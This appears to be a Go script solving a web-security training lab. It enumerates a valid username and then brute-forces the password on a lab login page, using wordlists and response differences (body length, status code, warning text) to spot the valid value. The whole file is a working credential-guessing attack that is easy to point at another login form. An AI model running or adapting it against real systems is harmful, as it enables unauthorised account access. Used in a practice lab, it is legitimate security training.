package main

import (
	"bytes"
	"fmt"
	"io"
	"log"
	"mime/multipart"
	"net/http"
	"net/http/cookiejar"
	"os"
	"regexp"
	"strconv"
	"strings"
	"time"
)

var url = "https://0ad7005204c418ac805699c6002b002d.web-security-academy.net/login"

func writeFields(writer *multipart.Writer, textFields map[string]string) {
	for key, val := range textFields {
		if err := writer.WriteField(key, val); err != nil {
			log.Fatalf("add field: %q: %v", key, err)
		}
	}
	if err := writer.Close(); err != nil {
		log.Fatalf("close writer: %v", err)
	}
}

func createClient() *http.Client {
	jar, err := cookiejar.New(nil)
	if err != nil {
		log.Fatalf("create cookie jar: %v", err)
	}

  client := &http.Client{
    Timeout: 10 * time.Second,
    Jar:     jar,
  }
	return client
}

func readLines(filePath string) []string {
	data, err := os.ReadFile(filePath)
	if err != nil {
		log.Fatalf("read file: %s, %v", filePath, err)
	}

	lines := strings.Split(strings.TrimRight(string(data), "\n"), "\n")
	return lines
}

func sendRequest(client *http.Client, url string, body *bytes.Buffer, contentType string) (*http.Response, []byte) {
	req, err := http.NewRequest(http.MethodPost, url, body)
	if err != nil {
		log.Fatalf("create request: %v", err)
	}
	req.Header.Set("Content-Type", contentType)

	resp, err := client.Do(req)
	if err != nil {
		log.Fatalf("send request: %v", err)
	}

	content, err := io.ReadAll(resp.Body)
	resp.Body.Close()
	if err != nil {
		log.Fatalf("read response body: %v", err)
	}

	return resp, content
}

// How Metric Scores
// For each metirc, find the size of its smallest bucket (minSize). If minSize == -1, skip the metric (no observations).
// Give every candidate in those smallest buckets credit from that metric.
// A simple weight is 1 / float64(bucketSize): a singleton bucket earns 1.0, a size-2 bucket earns 0.5, etc.
// This treats len(bucket) == 1 as a strong signal without forcing every metric to agree.
// Sum the weights across metrics so candidateScores[c] += 1 / bucketSize
//  - Track a candidateEvidence map storing which metrics contributed (for diagnostics).
//  - Pick the candidate with the highest score. If two candidates tie (within a tiny epsilon), log that manual verification
//    is needed.
//  - Optionally require a minimum score (e.g. > 1.0) so you don’t return a value if every metric has very large buckets.
//  - Return *string plus the score/evidence if you want to print them.

func inferCandidate(metrics []Metric) *string {
	candidateScores := make(map[string]float64)
  candidateEvidence := make(map[string][]string)

	for i := range metrics {
		metric := &metrics[i]
		fmt.Printf("metric[%s] buckets:\n", metric.Name)

		var minBucket []string
		for bucket, entries := range metric.Groups {
			fmt.Printf("  %s -> %v\n", bucket, entries)
			if minBucket == nil || len(entries) < len(minBucket) {
				minBucket = entries
			}
		}

		// skip the following logic if Groups is empty
		if minBucket == nil {
			continue
		}
    score := 1.0 / float64(len(minBucket))
    for _, entry := range minBucket {
      candidateScores[entry] += score
      candidateEvidence[entry] = append(candidateEvidence[entry], metric.Name)
    }

	}

	var finalCandidates []string
  var minimumRequiredScore float64 = 0.8

	for candidate, score := range candidateScores {
    if score > minimumRequiredScore {
     finalCandidates = append(finalCandidates, candidate) 
    }
	}

	if len(finalCandidates) == 1 {
		result := finalCandidates[0]
		return &result
	}

	if len(finalCandidates) > 1 {
		log.Fatalf("ambiguous candidates found across metrics: %v", finalCandidates)
	}


	return nil
}

// Metric captures one dimension we can use to tell responses apart (body size, status code, etc.).
type Metric struct {
	Name     string
	Evaluate func(*http.Response, []byte) string
	Groups   map[string][]string
}

func NewMetric(name string, evaluate func(*http.Response, []byte) string) Metric {
	return Metric{
		Name:     name,
		Evaluate: evaluate,
		Groups:   make(map[string][]string),
	}
}

type EnumDefault struct {
	Username string
	Password string
}

func enum(filePath string, enumDefault *EnumDefault, enumType string, metrics []Metric) *string {
	if len(metrics) == 0 {
		log.Fatalf("no metrics provided for enum type %s", enumType)
	}

	// Make sure every metric has a bucket map; we mutate these while iterating.
	for i := range metrics {
		if metrics[i].Groups == nil {
			metrics[i].Groups = make(map[string][]string)
		}
	}

	client := createClient()
	// retrieve session cookie
	resp, err := client.Get(url)
	if err != nil {
		fmt.Printf("get url: %v", err)
	}
	// When you use Go’s http.Client, it keeps the underlying TCP connections alive so later requests to the same host can reuse them. That way the client avoids paying the setup cost (DNS, TCP handshake, TLS negotiation) for every request. For reuse to work, each response body has to be read to completion (or explicitly closed) so the connection goes back into the pool. If you bail out without closing/draining the body, that connection is stuck in limbo and can’t be reused.
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()

	textFields := map[string]string{
		"username": "user",
		"password": "pass",
	}

	if enumDefault != nil {
		if enumDefault.Username != "" {
			textFields["username"] = enumDefault.Username
		}
		if enumDefault.Password != "" {
			textFields["password"] = enumDefault.Password
		}
	}

	lines := readLines(filePath)

	for _, line := range lines {
		textFields[enumType] = line

		body := &bytes.Buffer{}
		writer := multipart.NewWriter(body)

		writeFields(writer, textFields)

		resp, content := sendRequest(client, url, body, writer.FormDataContentType())

		// fmt.Printf("[%d] %s -> %d\n", resp.StatusCode, line, len(content))

		for i := range metrics {
			key := metrics[i].Evaluate(resp, content)
			metrics[i].Groups[key] = append(metrics[i].Groups[key], line)
		}
	}

	candidate := inferCandidate(metrics)
	return candidate
}

func defaultMetrics() []Metric {
	// Body length is still a useful baseline, but pairing it with the status code shows
	// how multiple metrics can be combined without changing the enum logic.
	return []Metric{
		NewMetric("body-length", func(resp *http.Response, content []byte) string {
			return strconv.Itoa(len(content))
		}),
		NewMetric("status-code", func(resp *http.Response, content []byte) string {
			return strconv.Itoa(resp.StatusCode)
		}),
		NewMetric("error-message", func(resp *http.Response, content []byte) string {
			re := regexp.MustCompile(`<p class=is-warning[^>]*>(.*?)</p>`)
			matches := re.FindSubmatch(content)
			if len(matches) > 1 {
				text := string(matches[1])
				return text
			}
			return ""
		}),
	}
}

func main() {
	username := enum("usernames.txt", &EnumDefault{Username: "user", Password: "pass"}, "username", defaultMetrics())
	if username == nil {
		log.Fatalf("username enumeration failed; no unique candidate found")
	} else {
    fmt.Printf("Found username: %s\n", *username)
   }

	password := enum("passwords.txt", &EnumDefault{Username: *username, Password: "pass"}, "password", defaultMetrics())
	if password == nil {
		log.Fatalf("password enumeration failed; no unique candidate found")
	} else {
    fmt.Printf("Found pass: %s\n", password)
  }
}
